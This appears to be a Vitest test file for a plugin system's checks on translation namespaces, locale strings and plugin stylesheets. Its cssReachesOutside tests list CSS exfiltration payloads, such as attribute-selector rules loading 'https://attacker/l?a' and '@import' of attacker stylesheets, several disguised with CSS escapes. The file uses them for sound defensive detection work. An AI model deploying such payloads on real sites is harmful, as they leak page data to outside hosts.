import { describe, expect, it } from "vitest";
import { NAMESPACES } from "@/lib/locales";
import {
  cssReachesOutside,
  isAppNamespace,
  mayFillNamespace,
  mayRegisterTranslations,
} from "./pluginNamespace";

describe("mayFillNamespace", () => {
  it("keeps a core plugin's namespace for that plugin alone", () => {
    expect(mayFillNamespace("glyph.core.maps", "glyph.core.maps")).toBe(true);
    for (const other of ["com.x.demo", "glyph.core.mermaid", "glyph.core.map"]) {
      expect(mayFillNamespace(other, "glyph.core.maps"), other).toBe(false);
    }
  });

  it("refuses the app's own namespaces to every plugin, a core one too", () => {
    expect(mayFillNamespace("com.x.demo", "plugins")).toBe(false);
    expect(mayFillNamespace("glyph.core.maps", "common")).toBe(false);
  });

  it("leaves any other namespace to whichever plugin fills it", () => {
    expect(mayFillNamespace("com.x.demo", "myplugin")).toBe(true);
    expect(mayFillNamespace("com.x.demo", "com.x.other")).toBe(true);
    // Not under the reserved prefix: the prefix ends in a dot.
    expect(mayFillNamespace("com.x.demo", "glyph.corex")).toBe(true);
  });
});

describe("mayRegisterTranslations", () => {
  it("allows a plain locale under a namespace the plugin may fill", () => {
    expect(mayRegisterTranslations("com.x.demo", "en", "myplugin")).toBe(true);
    expect(mayRegisterTranslations("com.x.demo", "zh-Hant", "com.x.demo")).toBe(true);
    expect(mayRegisterTranslations("com.x.demo", "en", "plugins")).toBe(false);
  });

  it("refuses a locale holding a dot, which i18next would read as a path into a namespace", () => {
    expect(mayRegisterTranslations("com.x.demo", "en.plugins", "consent")).toBe(false);
    expect(mayRegisterTranslations("com.x.demo", "en.plugins.consent.title", "text")).toBe(false);
  });

  it("refuses a locale or a namespace that is not text, without throwing", () => {
    for (const notText of [undefined, null, 1, {}, ["en"]]) {
      expect(mayRegisterTranslations("com.x.demo", notText, "myplugin")).toBe(false);
      expect(mayRegisterTranslations("com.x.demo", "en", notText)).toBe(false);
    }
  });
});

describe("isAppNamespace", () => {
  it("names every bundle the app registers", () => {
    for (const ns of NAMESPACES) {
      expect(isAppNamespace(ns), ns).toBe(true);
    }
    expect(isAppNamespace("plugins")).toBe(true);
  });

  it("leaves a plugin's own namespaces alone", () => {
    for (const ns of ["myplugin", "com.x.demo", "com.x.demo.panel", "pluginsx", "Plugins", ""]) {
      expect(isAppNamespace(ns), ns).toBe(false);
    }
  });
});

describe("cssReachesOutside", () => {
  it("flags requests a stylesheet would make", () => {
    for (const css of [
      'a[href^="https://internal"]{background:url(https://attacker/l?a)}',
      "body{background: URL( 'x.png' )}",
      "body{background:image-set('a.png' 1x)}",
      '@import "https://attacker/x.css";',
      "@IMPORT url(x.css);",
    ]) {
      expect(cssReachesOutside(css), css).toBe(true);
    }
  });

  it("flags requests spelled with CSS escapes", () => {
    for (const css of [
      String.raw`a[href^="https://internal"]{background:\75rl(https://attacker/l?a)}`,
      String.raw`body{background:u\rl(x.png)}`,
      String.raw`body{background:\55 RL(x.png)}`,
      String.raw`body{background:\000075rl(x.png)}`,
      `body{background:${String.raw`\75`}\r\nrl(x.png)}`,
      `body{background:${String.raw`\75`}\frl(x.png)}`,
      String.raw`body{background:\69mage-set('a.png' 1x)}`,
      String.raw`@\69mport "https://attacker/x.css";`,
      String.raw`@im\port "x.css";`,
    ]) {
      expect(cssReachesOutside(css), css).toBe(true);
    }
  });

  it("passes plain styling through", () => {
    for (const css of [
      "body{color:red}",
      ".x{content:'url'}",
      ".curl{margin:0}",
      ".import-button{display:none}",
      String.raw`.md\:flex{display:flex}`,
      String.raw`blockquote::before{content:"\201C"}`,
      String.raw`.x{content:"\\75rl("}`,
      String.raw`.x{content:"\10FFFF\110000"}`,
    ]) {
      expect(cssReachesOutside(css), css).toBe(false);
    }
  });
});
